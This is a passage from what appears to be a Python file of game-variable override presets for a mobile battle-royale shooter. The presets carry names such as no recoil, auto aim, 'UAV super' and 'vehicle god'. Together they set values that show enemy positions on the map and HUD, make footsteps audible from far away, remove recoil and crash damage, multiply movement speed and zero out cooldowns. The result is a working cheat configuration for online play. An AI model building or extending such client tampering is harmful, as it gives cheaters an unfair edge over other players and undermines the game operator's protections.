    "ActiveSkillCameraFOV": {"var_type": "float", "var_value": "120.0"},
    "GrapplingHookGunFOV": {"var_type": "float", "var_value": "120.0"},
    "JumpPadUpFOV": {"var_type": "float", "var_value": "120.0"},
    "JumpPadFOVFadeInDuration": {"var_type": "float", "var_value": "0.0"},
    "JumpPadFOVFadeOutDuration": {"var_type": "float", "var_value": "0.0"},
}

NO_CAMERA_SHAKE_OVERRIDES = {
    "SkyDivingCameraShakeFactor": {"var_type": "float", "var_value": "0.0"},
    "ParachutingCameraShakeFactor": {"var_type": "float", "var_value": "0.0"},
    "ParachutingCameraShakeDuring": {"var_type": "float", "var_value": "0.0"},
    "LandingCameraShakeDuration": {"var_type": "float", "var_value": "0.0"},
    "LandingCameraShakeFactor": {"var_type": "float", "var_value": "0.0"},
    "PVPFireShakeEnable": {"var_type": "bool", "var_value": "false"},
    "PVEFireShakeEnable": {"var_type": "bool", "var_value": "false"},
}

HUD_NAMES_PRO_OVERRIDES = {
    "SPHudNameScale": {"var_type": "float", "var_value": "3.0"},
    "SPHudNameFixedRadius": {"var_type": "float", "var_value": "9999.0"},
    "SPHudNameFreeRadius": {"var_type": "float", "var_value": "9999.0"},
    "SPHudNameShiftRadius": {"var_type": "float", "var_value": "9999.0"},
    "SPHudNameSightingAlpha": {"var_type": "float", "var_value": "1.0"},
    "SPHudNameMinAlpha": {"var_type": "float", "var_value": "1.0"},
    "SPHudNameMaxAlpha": {"var_type": "float", "var_value": "1.0"},
    "SPHudNameStartChangeAlphaDistance": {"var_type": "float", "var_value": "9999.0"},
    "SPHudNameMinAlphaDistance": {"var_type": "float", "var_value": "9999.0"},
    "SpectatorNamePlateScaleOffset": {"var_type": "float", "var_value": "3.0"},
    "SpectatorNamePlateScaleOffsetMiniMap": {"var_type": "float", "var_value": "3.0"},
    "PlayerHudNameInSkyOffset": {"var_type": "float", "var_value": "3.0"},
}

SPRINT_COMBO_OVERRIDES = {
    "RunSpeed": {"var_type": "float", "var_value": "10.0"},
    "DashSpeedScale": {"var_type": "float", "var_value": "2.0"},
    "CrouchSpeed": {"var_type": "float", "var_value": "7.0"},
    "CreepSpeed": {"var_type": "float", "var_value": "5.0"},
    "SwimSpeed": {"var_type": "float", "var_value": "7.0"},
    "SwimDashScale": {"var_type": "float", "var_value": "2.0"},
    "ShoalSpeedScale": {"var_type": "float", "var_value": "2.0"},
    "CatapultSpeed": {"var_type": "float", "var_value": "50.0"},
    "StropSpeed": {"var_type": "float", "var_value": "7.0"},
    "HealingWalkSpeedScale": {"var_type": "float", "var_value": "1.0"},
    "CarryingWalkSpeedScale": {"var_type": "float", "var_value": "1.0"},
}

SWIM_PRO_OVERRIDES = {
    "SwimSpeed": {"var_type": "float", "var_value": "15.0"},
    "SwimSurfSpeed": {"var_type": "float", "var_value": "15.0"},
    "SwimDashScale": {"var_type": "float", "var_value": "5.0"},
    "ShoalSpeedScale": {"var_type": "float", "var_value": "3.0"},
    "CanSwimSurfing": {"var_type": "bool", "var_value": "true"},
}

FLY_GLIDE_PRO_OVERRIDES = {
    "FoldWingGlidingStartMinHeight": {"var_type": "float", "var_value": "0.0"},
    "FoldWingGlidingAutoStopHeight": {"var_type": "float", "var_value": "0.0"},
    "FoldWingGlidingManualStopMinTime": {"var_type": "float", "var_value": "999.0"},
    "FoldWingGlidingHSpeed": {"var_type": "float", "var_value": "30.0"},
    "FoldWingGlidingVSpeed": {"var_type": "float", "var_value": "8.0"},
    "FoldWingFallingVSpeed": {"var_type": "float", "var_value": "2.0"},
    "FoldWingGlidingAngleDelta": {"var_type": "float", "var_value": "90.0"},
    "EnableSkySurfing": {"var_type": "bool", "var_value": "true"},
    "SkySurfingRotationSpeed": {"var_type": "float", "var_value": "90.0"},
    "SkySurfingSpeedDelta": {"var_type": "float", "var_value": "50.0"},
    "SkySurfingStanceButtonOffHeight": {"var_type": "float", "var_value": "999.0"},
    "SkyDivingSpeedDelta": {"var_type": "float", "var_value": "50.0"},
    "SkyDivingRotationSpeed": {"var_type": "float", "var_value": "90.0"},
}

FAST_SWITCH_PRO_OVERRIDES = {
    "SwapWeaponCD": {"var_type": "float", "var_value": "0.0"},
    "SwapWeaponInterval": {"var_type": "float", "var_value": "0.0"},
    "SwitchWeaponInterval": {"var_type": "float", "var_value": "0.0"},
    "GroupInviteCoolDown": {"var_type": "float", "var_value": "0.0"},
    "CardCoolDownCasual": {"var_type": "int", "var_value": "0"},
    "CardCoolDownAdvanced": {"var_type": "int", "var_value": "0"},
}

ANIM_SPEED_PRO_OVERRIDES = {
    "AnimSpeedRunFist": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedRunPistol": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedRunGun": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedRunAWM": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedDash": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedCrouch": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedCrawl": {"var_type": "float", "var_value": "3.0"},
    "AnimSpeedSwim": {"var_type": "float", "var_value": "3.0"},
    "MaxAnimSpeed": {"var_type": "float", "var_value": "5.0"},
}

NO_RECOIL_PRO_OVERRIDES = {
    "IsCrouchScatterOpen": {"var_type": "bool", "var_value": "false"},
    "CrouchScatterAngle": {"var_type": "float", "var_value": "0.0"},
    "CrouchScatterTime": {"var_type": "float", "var_value": "0.0"},
    "IsLyingScatterOpen": {"var_type": "bool", "var_value": "false"},
    "GunFireBoneDeltaAngeX": {"var_type": "float", "var_value": "0.0"},
    "GunFireBoneDeltaAngeX_Crouch": {"var_type": "float", "var_value": "0.0"},
    "GunFireBoneDeltaAngeZ_Crouch": {"var_type": "float", "var_value": "0.0"},
    "IKBoneRotateSpeed": {"var_type": "float", "var_value": "0.0"},
    "NoHeadshotTimeAfterPoseSwitch": {"var_type": "float", "var_value": "0.0"},
}

VEHICLE_PRO_V3_OVERRIDES = {
    "CarCrashProtectTimeForHitPlayer": {"var_type": "float", "var_value": "999.0"},
    "CarCrashProtectTimeForHitCar": {"var_type": "float", "var_value": "999.0"},
    "CarCrashProtectTimeForHitWall": {"var_type": "float", "var_value": "999.0"},
    "CarCrashDamageScaleToPlayer": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleToTeamate": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleToVehicle": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleWhenHitWall": {"var_type": "float", "var_value": "0.0"},
    "VehicleKillPersonMinSpeedSqr": {"var_type": "float", "var_value": "0.0"},
    "VehicleSkinHideDelay": {"var_type": "float", "var_value": "0.0"},
}

BALLISTIC_PRO_OVERRIDES = {
    "MissileTraceLength": {"var_type": "float", "var_value": "999.0"},
    "MissileStartPosOffsetFactor": {"var_type": "float", "var_value": "2.0"},
    "GunTraceHitDistanceThreshold": {"var_type": "float", "var_value": "9999.0"},
    "ShootTraceAdjustmentDistanceThreshold": {"var_type": "float", "var_value": "0.0"},
    "EnableShootTraceAdjustment": {"var_type": "bool", "var_value": "true"},
    "OneShotLimitInOneFrame": {"var_type": "int", "var_value": "999"},
}

EMOTE_MASTER_OVERRIDES = {
    "FollowEmoteHeadCount": {"var_type": "int", "var_value": "99"},
    "FollowEmoteDriverDistance": {"var_type": "float", "var_value": "50.0"},
    "FollowEmotePassengerDistance": {"var_type": "float", "var_value": "50.0"},
    "FollowEmoteMaxHeightDiff": {"var_type": "float", "var_value": "50.0"},
    "FollowEmoteRenderSnapDistance": {"var_type": "float", "var_value": "0.0"},
    "FollowEmoteDissolveDelay": {"var_type": "float", "var_value": "0.0"},
    "FollowEmoteResponseBubbleDuration": {"var_type": "float", "var_value": "0.0"},
    "FollowEmoteButtonEffectDuration": {"var_type": "float", "var_value": "0.0"},
    "MultiPlayerEmoteDriverDistance": {"var_type": "float", "var_value": "99.0"},
    "MultiPlayerEmotePassengerDistance": {"var_type": "float", "var_value": "99.0"},
    "MultiPlayerEmotePassengerMaxHeight": {"var_type": "float", "var_value": "99.0"},
    "MultiPlayerEmoteViewDistance": {"var_type": "float", "var_value": "99.0"},
    "MaxEmoteFollower": {"var_type": "uint", "var_value": "99"},
    "AlwaysCanShowEmotePanel": {"var_type": "bool", "var_value": "true"},
    "SuperEmoteFakeLikeMaxCount": {"var_type": "int", "var_value": "9999"},
    "EmoteLeaderRange": {"var_type": "float", "var_value": "9999.0"},
    "Superemotetriggerrange": {"var_type": "float", "var_value": "9999.0"},
    "SuperemoteBtnHideTime": {"var_type": "float", "var_value": "9999.0"},
    "SuperEmoteChangeAimRotation": {"var_type": "bool", "var_value": "true"},
    "FollowEmoteSwitch": {"var_type": "bool", "var_value": "true"},
    "EnableFollowEmoteInCSMode": {"var_type": "bool", "var_value": "true"},
    "MultiPlayerEmoteIsDisVFX": {"var_type": "bool", "var_value": "false"},
}

SILENT_SELF_OVERRIDES = {
    "WhizBySoundHappenRate": {"var_type": "float", "var_value": "0.0"},
    "WhizBySoundVolumeMin": {"var_type": "float", "var_value": "0.0"},
    "WhizBySoundVolumeMax": {"var_type": "float", "var_value": "0.0"},
    "SilenceWeaponHintRange": {"var_type": "float", "var_value": "0.0"},
    "PriorityStepVolumeRate": {"var_type": "float", "var_value": "0.0"},
    "VehicleHitSoundMinSpeedSqr": {"var_type": "float", "var_value": "0.0"},
    "SelfLowVolumeLevel": {"var_type": "int", "var_value": "0"},
    "OwnPlayerVoice": {"var_type": "int", "var_value": "0"},
}

AWARE_ENEMY_OVERRIDES = {
    "FireSoundMiddleSqrRange": {"var_type": "float", "var_value": "99999.0"},
    "FireSoundLongSqrRange": {"var_type": "float", "var_value": "99999.0"},
    "FootstepMaxAudibleDistanceSqr": {"var_type": "float", "var_value": "99999.0"},
    "BulletDropSoundDelay": {"var_type": "float", "var_value": "0.0"},
    "OtherUserHighVolumeLevel": {"var_type": "int", "var_value": "99"},
    "OtherUserVoiceMaxLevel": {"var_type": "int", "var_value": "99"},
    "EnableFootstepMaterial": {"var_type": "bool", "var_value": "true"},
    "VehicleSpeedEulerPerKm": {"var_type": "float", "var_value": "0.0"},
    "VehicleHitSoundMinSpeedSqr": {"var_type": "float", "var_value": "0.0"},
}

UAV_SUPER_OVERRIDES = {
    "UavRange": {"var_type": "float", "var_value": "99999.0"},
    "UavModelDisplayRange": {"var_type": "float", "var_value": "99999.0"},
    "UavRevealTime": {"var_type": "float", "var_value": "99999.0"},
    "SensorBeaconHintAlwaysShow": {"var_type": "bool", "var_value": "true"},
    "SensorBeaconHintDutation": {"var_type": "float", "var_value": "99999.0"},
    "SensorBeaconHintCD": {"var_type": "float", "var_value": "0.0"},
    "RevengeInfoHintRange": {"var_type": "float", "var_value": "99999.0"},
    "EnableShowMaxHypePlayerPosInMap": {"var_type": "bool", "var_value": "true"},
    "EnableShowHypeEnemyHudLevel": {"var_type": "bool", "var_value": "true"},
    "EnableShowTargetOnMap": {"var_type": "bool", "var_value": "true"},
    "EnableShowTargetOnHud": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFireHint": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFootStepHint": {"var_type": "bool", "var_value": "true"},
    "EnableAutoEnemyMarkMerge": {"var_type": "bool", "var_value": "true"},
    "AutoEnemyMarkMergeDetectRange": {"var_type": "float", "var_value": "9999.0"},
    "AutoEnemyMarkDuration": {"var_type": "float", "var_value": "9999.0"},
    "PlayerAssistantItemMarkDistance": {"var_type": "float", "var_value": "99999.0"},
    "PlayerAssistantItemMarkTime": {"var_type": "float", "var_value": "9999.0"},
    "HudUAVHPRaycast": {"var_type": "bool", "var_value": "true"},
    "HudUAVHPRaycastInterval": {"var_type": "float", "var_value": "0.0"},
}

SPECTATOR_PRO_OVERRIDES = {
    "SpectatorCameraMoveSpeed": {"var_type": "float", "var_value": "99.0"},
    "SpectatorCameraFastMoveSpeedRatio": {"var_type": "float", "var_value": "20.0"},
    "SpectatorCamreraRotateSpeed": {"var_type": "float", "var_value": "99.0"},
    "SpectatorCameraMoveAcceleration": {"var_type": "float", "var_value": "999.0"},
    "SpectatorCameraMoveDeceleration": {"var_type": "float", "var_value": "999.0"},
    "SpectatorCameraMoveSpeedRatioMin": {"var_type": "float", "var_value": "0.0"},
    "SpectatorCameraMoveSpeedRatioMax": {"var_type": "float", "var_value": "20.0"},
    "SpectatorCameraRotateSpeedRatioMin": {"var_type": "float", "var_value": "0.0"},
    "SpectatorCameraRotateSpeedRatioMax": {"var_type": "float", "var_value": "20.0"},
    "SpectatorCameraSpeedChangeDelta": {"var_type": "float", "var_value": "99.0"},
    "SpectatorCameraMoveSpeedUp": {"var_type": "float", "var_value": "99.0"},
    "SpectatorCameraRotateSpeedUp": {"var_type": "float", "var_value": "99.0"},
    "SpectatorCameraMoveSlowDown": {"var_type": "float", "var_value": "0.0"},
    "SpectatorCameraRotateSlowDown": {"var_type": "float", "var_value": "0.0"},
    "SpectatorCameraRotate360Time": {"var_type": "float", "var_value": "0.1"},
    "SpectatorCameraHeight": {"var_type": "float", "var_value": "99.0"},
    "SpectatorCameraHDis": {"var_type": "float", "var_value": "0.5"},
    "SpectatorSoundRange": {"var_type": "float", "var_value": "99999.0"},
    "ObserverSwitchDelay": {"var_type": "float", "var_value": "0.0"},
    "ObserverUserControllerEnable": {"var_type": "bool", "var_value": "true"},
}

JUMPPAD_GOD_OVERRIDES = {
    "JumpPadUpFOV": {"var_type": "float", "var_value": "120.0"},
    "JumpPadFOVFadeInDuration": {"var_type": "float", "var_value": "0.0"},
    "JumpPadFOVFadeOutDuration": {"var_type": "float", "var_value": "0.0"},
    "JumpPadMaxHSpeed": {"var_type": "float", "var_value": "999.0"},
    "JumpPadFallingDefaultAnimNoramlizedTime": {"var_type": "float", "var_value": "0.0"},
    "MaxPropJumpPadAvailibleAngle": {"var_type": "float", "var_value": "180.0"},
    "JumpPadSmartFixAngle": {"var_type": "float", "var_value": "180.0"},
    "EnableJumpPadSmartCrossHair": {"var_type": "bool", "var_value": "true"},
    "CatapultSpeed": {"var_type": "float", "var_value": "999.0"},
    "PropCatapultSpeed": {"var_type": "float", "var_value": "999.0"},
    "CatapultHorizontalMinAngle": {"var_type": "float", "var_value": "-180.0"},
    "CatapultHorizontalMaxAngle": {"var_type": "float", "var_value": "180.0"},
    "CatapultVerticalMinAngle": {"var_type": "float", "var_value": "-90.0"},
    "CatapultVerticalMaxAngle": {"var_type": "float", "var_value": "90.0"},
}

GLIDER_PRO_OVERRIDES = {
    "FoldWingGlidingStartMinHeight": {"var_type": "float", "var_value": "0.0"},
    "FoldWingGlidingAutoStopHeight": {"var_type": "float", "var_value": "0.0"},
    "FoldWingGlidingManualStopMinTime": {"var_type": "float", "var_value": "999.0"},
    "FoldWingGlidingHSpeed": {"var_type": "float", "var_value": "99.0"},
    "FoldWingGlidingVSpeed": {"var_type": "float", "var_value": "20.0"},
    "FoldWingFallingVSpeed": {"var_type": "float", "var_value": "1.0"},
    "FoldWingGlidingAngleDelta": {"var_type": "float", "var_value": "180.0"},
    "ParachutingMaxAngleTilt": {"var_type": "float", "var_value": "90.0"},
    "ParachutingMinAngleTilt": {"var_type": "float", "var_value": "-90.0"},
    "ParachutingTiltSpeed": {"var_type": "float", "var_value": "99.0"},
    "ParachutingMaxAngleRoll": {"var_type": "float", "var_value": "180.0"},
    "ParachutingMinAngleRoll": {"var_type": "float", "var_value": "-180.0"},
    "ParachutingRollSpeed": {"var_type": "float", "var_value": "99.0"},
    "ParachutingTurningRadius": {"var_type": "float", "var_value": "1.0"},
    "ParachutingOpenDuration": {"var_type": "float", "var_value": "0.0"},
    "SkyDivingSpeedDelta": {"var_type": "float", "var_value": "99.0"},
    "SkyDivingRotationSpeed": {"var_type": "float", "var_value": "99.0"},
    "SkyDivingTimeToOpenParachute": {"var_type": "float", "var_value": "999.0"},
    "SkyDivingTimeToOpenParachuteRebornDelta": {"var_type": "float", "var_value": "999.0"},
    "SkyDivingForceToOpenParachuteHeight": {"var_type": "float", "var_value": "0.0"},
    "SkyDivingForceToOpenParachuteHeightRebornDelta": {"var_type": "float", "var_value": "0.0"},
    "RebornSkyDivingSpeedRate": {"var_type": "float", "var_value": "999.0"},
    "EnableSkySurfing": {"var_type": "bool", "var_value": "true"},
    "SkySurfingRotationSpeed": {"var_type": "float", "var_value": "99.0"},
    "SkySurfingSpeedDelta": {"var_type": "float", "var_value": "99.0"},
    "SkySurfingStanceButtonOffHeight": {"var_type": "float", "var_value": "999.0"},
    "CanSwimSurfing": {"var_type": "bool", "var_value": "true"},
}

PHOTO_MODE_PRO_OVERRIDES = {
    "EnableCameraModeRotation": {"var_type": "bool", "var_value": "true"},
    "CameraModeCanStopVideoWhenStarting": {"var_type": "bool", "var_value": "true"},
    "CameraModeScreenShotOpt": {"var_type": "bool", "var_value": "true"},
    "CAMERA_MODE_INGAME_VERTICAL_TEMPLATE_ENABLE": {"var_type": "bool", "var_value": "true"},
    "CAMERA_MODE_PROJECTILE_WEAPON_FIRE_POSITION_FIXED": {"var_type": "bool", "var_value": "true"},
    "CAMERA_MODE_HUD_ALPHA": {"var_type": "float", "var_value": "0.0"},
    "CAMERA_MODE_MAIN_PANEL_MIN_ALPHA": {"var_type": "float", "var_value": "0.0"},
    "CAMERA_MODE_LOOP_EMOTE_DURATION": {"var_type": "float", "var_value": "9999.0"},
    "CAMERA_MODE_LOOP_EMOTE_DURATION_LOBBY": {"var_type": "float", "var_value": "9999.0"},
    "CAMERA_MODE_INGAME_ZOOM_MIN": {"var_type": "float", "var_value": "0.1"},
    "CAMERA_MODE_INGAME_ZOOM_MAX": {"var_type": "float", "var_value": "99.0"},
    "CAMERA_MODE_OUTGAME_ZOOM_MAX": {"var_type": "string", "var_value": "99.0"},
    "CAMERA_MODE_OUTGAME_ZOOM_DIST": {"var_type": "string", "var_value": "99.0"},
    "EnableFreeViewFixedMode": {"var_type": "bool", "var_value": "true"},
}

AUTO_AIM_PRO_OVERRIDES = {
    "EnableAimAssistChange": {"var_type": "bool", "var_value": "true"},
    "NeedAimAssistOnChargeFinish": {"var_type": "bool", "var_value": "true"},
    "EnableAimAssistWhenStropDash": {"var_type": "bool", "var_value": "true"},
    "EnableBeAimAssistWhenStropDash": {"var_type": "bool", "var_value": "true"},
    "EnableSkillIgnoreAimAssistInVehicle": {"var_type": "bool", "var_value": "true"},
    "AimAssistTeammateScore": {"var_type": "float", "var_value": "0.0"},
    "AimAssistDragOutKnockdownMinDis": {"var_type": "float", "var_value": "0.0"},
    "IgnoreEnemyInAimingAdjust": {"var_type": "bool", "var_value": "true"},
    "CrossHairNullTargetDefaultAimingRed": {"var_type": "bool", "var_value": "true"},
    "EnableNewCrossHairTypeAimColor": {"var_type": "bool", "var_value": "true"},
    "EnableCrossHairColorChange": {"var_type": "bool", "var_value": "true"},
    "NoHeadshotTimeAfterPoseSwitch": {"var_type": "float", "var_value": "0.0"},
    "IsCrouchScatterOpen": {"var_type": "bool", "var_value": "false"},
    "IsLyingScatterOpen": {"var_type": "bool", "var_value": "false"},
    "CrouchScatterAngle": {"var_type": "float", "var_value": "0.0"},
    "CrouchScatterTime": {"var_type": "float", "var_value": "0.0"},
}

VEHICLE_GOD_OVERRIDES = {
    "CarCrashProtectTimeForHitPlayer": {"var_type": "float", "var_value": "999.0"},
    "CarCrashProtectTimeForHitCar": {"var_type": "float", "var_value": "999.0"},
    "CarCrashProtectTimeForHitWall": {"var_type": "float", "var_value": "999.0"},
    "CarCrashDamageScaleToPlayer": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleToTeamate": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleToVehicle": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleToPlayerInVehicle": {"var_type": "float", "var_value": "0.0"},
    "CarCrashDamageScaleWhenHitWall": {"var_type": "float", "var_value": "0.0"},
    "VehicleKillPersonMinSpeedSqr": {"var_type": "float", "var_value": "0.0"},
    "VehicleSpeedEulerPerKm": {"var_type": "float", "var_value": "0.0"},
    "VehicleSkinHideDelay": {"var_type": "float", "var_value": "0.0"},
    "CarCrashSpeedScale": {"var_type": "float", "var_value": "0.0"},
    "CarCrashAngle": {"var_type": "float", "var_value": "0.0"},
    "UseNewCarCrash": {"var_type": "bool", "var_value": "false"},
    "VehicleResetTime": {"var_type": "float", "var_value": "0.0"},
    "VehicleResetThresholdSpped": {"var_type": "float", "var_value": "9999.0"},
    "DisableFlySnowEffect": {"var_type": "bool", "var_value": "true"},
    "EnableVehicleGroundPenetrationFix": {"var_type": "bool", "var_value": "false"},
}

HIT_SHOW_PRO_OVERRIDES = {
    "EnableHeadShotHitEffect": {"var_type": "bool", "var_value": "true"},
    "HeadShotVFXLifeTime": {"var_type": "float", "var_value": "99.0"},
    "HeadShotHitEffectCooldown": {"var_type": "float", "var_value": "0.0"},
    "HeadShotHitEffectLifeTime": {"var_type": "float", "var_value": "99.0"},
    "HitFeedbackSoundCD": {"var_type": "float", "var_value": "0.0"},
    "HitFeedbackPromotion_ArmorBody_On": {"var_type": "bool", "var_value": "true"},
    "HitFeedbackPromotion_ArmorBody_HighlightTime": {"var_type": "float", "var_value": "99.0"},
    "HitFeedbackPromotion_ArmorBody_ShowTime": {"var_type": "float", "var_value": "99.0"},
    "HitFeedbackPromotion_ArmorBody_FadeTime": {"var_type": "float", "var_value": "0.0"},
    "HitFeedbackPromotion_ArmorBody_DisappearTime": {"var_type": "float", "var_value": "99.0"},
    "HitFeedbackPromotion_Vest_SoundDelay": {"var_type": "float", "var_value": "0.0"},
    "HitFeedbackPromotion_Helmet_SoundDelay": {"var_type": "float", "var_value": "0.0"},
    "HudHurtHint_DamageMin": {"var_type": "int", "var_value": "1"},
    "HudHurtHint_DamageMax": {"var_type": "int", "var_value": "999"},
    "HudHurtHint_ScaleMin": {"var_type": "float", "var_value": "10.0"},
    "HudHurtHint_ScaleMax": {"var_type": "float", "var_value": "10.0"},
    "ShowHitTrace": {"var_type": "bool", "var_value": "true"},
    "ShowHighPosHitHint": {"var_type": "bool", "var_value": "true"},
    "HighPosHitHintDistance": {"var_type": "float", "var_value": "999.0"},
    "Hint3DDisplayDuration": {"var_type": "float", "var_value": "99.0"},
    "HitmarkerTypeDefaultValue": {"var_type": "int", "var_value": "3"},
}

MULTI_PING_PRO_OVERRIDES = {
    "MultipleLobbyPing": {"var_type": "bool", "var_value": "true"},
    "PingCount": {"var_type": "int", "var_value": "99"},
    "Ping1": {"var_type": "int", "var_value": "10"},
    "Ping2": {"var_type": "int", "var_value": "20"},
    "PingMaxValue": {"var_type": "int", "var_value": "999"},
    "PingColor": {"var_type": "bool", "var_value": "true"},
    "CustomizedIntervalPingCounter": {"var_type": "bool", "var_value": "true"},
    "HidePingSignal": {"var_type": "bool", "var_value": "false"},
    "PingTimeout": {"var_type": "float", "var_value": "99.0"},
    "TCPPingTimeout": {"var_type": "float", "var_value": "99.0"},
    "AutoPingSyncToBackend": {"var_type": "bool", "var_value": "true"},
}

MOVEMENT_MASTER_PRO_OVERRIDES = {
    "FreeMoveAngularSpeed": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedStand": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedCrouch": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedCreep": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedKnockDown": {"var_type": "float", "var_value": "9999.0"},
    "ResetRotationSpeed": {"var_type": "float", "var_value": "9999.0"},
    "MaxSwingPitch": {"var_type": "float", "var_value": "90.0"},
    "MaxSwingRoll": {"var_type": "float", "var_value": "90.0"},
    "EnableInternalSetRotation": {"var_type": "bool", "var_value": "true"},
    "MaxRunSpeedUpScale": {"var_type": "float", "var_value": "3.0"},
    "MaxDashSpeedUpScale": {"var_type": "float", "var_value": "3.0"},
    "MaxWeaponAndSkillRunSpeedUpScale": {"var_type": "float", "var_value": "3.0"},
    "MaxUGCSpeedUpScale": {"var_type": "float", "var_value": "3.0"},
    "AccelerationOnFalling": {"var_type": "float", "var_value": "999.0"},
    "EnableAccelerationOnFalling": {"var_type": "bool", "var_value": "true"},
    "EnableCrossOverOnJumpAscent": {"var_type": "bool", "var_value": "true"},
    "EnableDashInFiring": {"var_type": "bool", "var_value": "true"},
    "EnableDashInClimb": {"var_type": "bool", "var_value": "true"},
    "EnableDashInHighFalling": {"var_type": "bool", "var_value": "true"},
    "EnableSlideOffFallingChangeDir": {"var_type": "bool", "var_value": "true"},
}

REPLAY_PRO_OVERRIDES = {
    "AllowInGameReplayKit": {"var_type": "bool", "var_value": "true"},
    "ReplayEnableConfirmBox": {"var_type": "bool", "var_value": "false"},
    "ReplaykitMaxDuration": {"var_type": "float", "var_value": "9999.0"},
    "ReplaykitMinStorageGB": {"var_type": "float", "var_value": "0.0"},
    "MobileReplay_Enabled": {"var_type": "bool", "var_value": "true"},
    "MobileReplay_ForceOpen": {"var_type": "bool", "var_value": "true"},
    "MobileReplay_RecordPing": {"var_type": "bool", "var_value": "false"},
    "MobileReplay_SaveAfterPlay": {"var_type": "bool", "var_value": "true"},
    "MobileReplay_WhiteListForceSaveWhenPlay": {"var_type": "bool", "var_value": "true"},
    "MobileReplay_MinDiskSpace": {"var_type": "float", "var_value": "0.0"},
    "ReplayAutoAccelerateTime": {"var_type": "float", "var_value": "0.0"},
    "ReplayAutoSnapTime": {"var_type": "float", "var_value": "0.0"},
    "MaxTempReplayNumber": {"var_type": "int", "var_value": "999"},
    "UserUnityPlayerHighlihtPlayer": {"var_type": "bool", "var_value": "true"},
    "IsTeamingReplayEnable": {"var_type": "bool", "var_value": "true"},
    "UseMinimalEncoder": {"var_type": "bool", "var_value": "true"},
}

VIEW_DISTANCE_PRO_OVERRIDES = {
    "VegetationNewViewDistance": {"var_type": "int", "var_value": "999"},
    "RTShadowDistance": {"var_type": "float", "var_value": "9999.0"},
    "RTShadowDistanceOnAndroid": {"var_type": "float", "var_value": "9999.0"},
    "RTShadowNormalBias": {"var_type": "float", "var_value": "0.0"},
    "PetVisibleRange": {"var_type": "float", "var_value": "9999.0"},
    "WaitStreamingTelDistance": {"var_type": "float", "var_value": "0.0"},
    "WaitStreamingTelDuration": {"var_type": "float", "var_value": "0.0"},
    "LowMemPreviewStreamRange": {"var_type": "int", "var_value": "9999"},
    "StreamerMaxParallel": {"var_type": "int", "var_value": "999"},
    "DefaultGlobalMaximumLOD": {"var_type": "int", "var_value": "999"},
}

UI_AUDIO_PRO_OVERRIDES = {
    "LobbyChatDispearDelay": {"var_type": "float", "var_value": "9999.0"},
    "LobbyChatShowTime": {"var_type": "float", "var_value": "9999.0"},
    "LiftTopMessageShowTime": {"var_type": "float", "var_value": "9999.0"},
    "LiftTopMessageListShowTime": {"var_type": "float", "var_value": "9999.0"},
    "ChatClanLuckyBagMessageShowTime": {"var_type": "float", "var_value": "9999.0"},
    "ScreenShotMessageWindowTime": {"var_type": "float", "var_value": "9999.0"},
    "TeamChatBubbleDuration": {"var_type": "float", "var_value": "9999.0"},
    "QuickChatShowTime": {"var_type": "float", "var_value": "9999.0"},
    "QuickChatSendCD": {"var_type": "float", "var_value": "0.0"},
    "CardCloseTime": {"var_type": "float", "var_value": "0.0"},
    "ClanGroupInviteIconShowTime": {"var_type": "float", "var_value": "9999.0"},
    "ClanGroupInviteCoolDownTime": {"var_type": "float", "var_value": "0.0"},
    "TransferLeaderCd": {"var_type": "float", "var_value": "0.0"},
}

HITMARKER_PRO_OVERRIDES = {
    "IsPoenHeadShotSound": {"var_type": "bool", "var_value": "true"},
    "ShowDamageInfoIcon": {"var_type": "bool", "var_value": "true"},
    "ShowWeaponDamageInfoIcon": {"var_type": "bool", "var_value": "true"},
    "ShowWeaponPVEDamageInfoIcon": {"var_type": "bool", "var_value": "true"},
    "AccumulatedDamageDelay": {"var_type": "float", "var_value": "0.0"},
    "AccumulateContinuousFireDelay": {"var_type": "float", "var_value": "0.0"},
    "EnableTotalDmaggeHitLast": {"var_type": "bool", "var_value": "true"},
    "EnableTotalDamageHitmarker": {"var_type": "bool", "var_value": "true"},
    "ShowSpDetail": {"var_type": "bool", "var_value": "true"},
    "ShowSpDetailDefaultSp": {"var_type": "bool", "var_value": "true"},
    "TakeDamageDetail_DamangeMergeFrame": {"var_type": "int", "var_value": "0"},
    "TakeDamageDetail_SavedHistoryCount": {"var_type": "int", "var_value": "999"},
    "DamageShieldEffect": {"var_type": "int", "var_value": "1"},
}

MAP_MARKER_PRO_OVERRIDES = {
    "MarkScreenOffsetTop": {"var_type": "float", "var_value": "0.0"},
    "MarkScreenOffsetBottom": {"var_type": "float", "var_value": "0.0"},
    "MarkScreenOffsetLeft": {"var_type": "float", "var_value": "0.0"},
    "MarkScreenOffsetRight": {"var_type": "float", "var_value": "0.0"},
    "ItemMarkScreenOffsetTop": {"var_type": "float", "var_value": "0.0"},
    "ItemMarkScreenOffsetBottom": {"var_type": "float", "var_value": "0.0"},
    "ItemMarkScreenOffsetLeft": {"var_type": "float", "var_value": "0.0"},
    "ItemMarkScreenOffsetRight": {"var_type": "float", "var_value": "0.0"},
    "ItemMarkPressThreshold": {"var_type": "float", "var_value": "0.0"},
    "ItemMarkObjectCheckDistance": {"var_type": "float", "var_value": "999.0"},
    "ItemMarkWndAutoHideTime": {"var_type": "float", "var_value": "999.0"},
    "EnableUIHudItemMarkBtn": {"var_type": "bool", "var_value": "true"},
    "InGameItemMarkOneClickInterval": {"var_type": "float", "var_value": "0.0"},
    "InGameItemMarkAlphaThreshold": {"var_type": "float", "var_value": "0.0"},
    "InGameItemMarkResponseShowEffectDuration": {"var_type": "float", "var_value": "99.0"},
